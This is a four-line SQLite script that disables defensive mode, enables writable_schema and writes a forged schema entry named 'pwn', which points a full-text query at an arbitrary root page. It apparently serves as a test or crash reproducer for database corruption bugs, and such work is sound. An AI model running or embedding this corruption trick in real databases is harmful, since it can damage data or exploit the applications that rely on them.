
.dbconfig defensive off
CREATE VIEW pwn AS SELECT 1 AS z;
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,'CREATE TABLE IF NOT EXISTS pwn AS SELECT docid FROM ft WHERE ft MATCH ''"tok1 tok2"''');
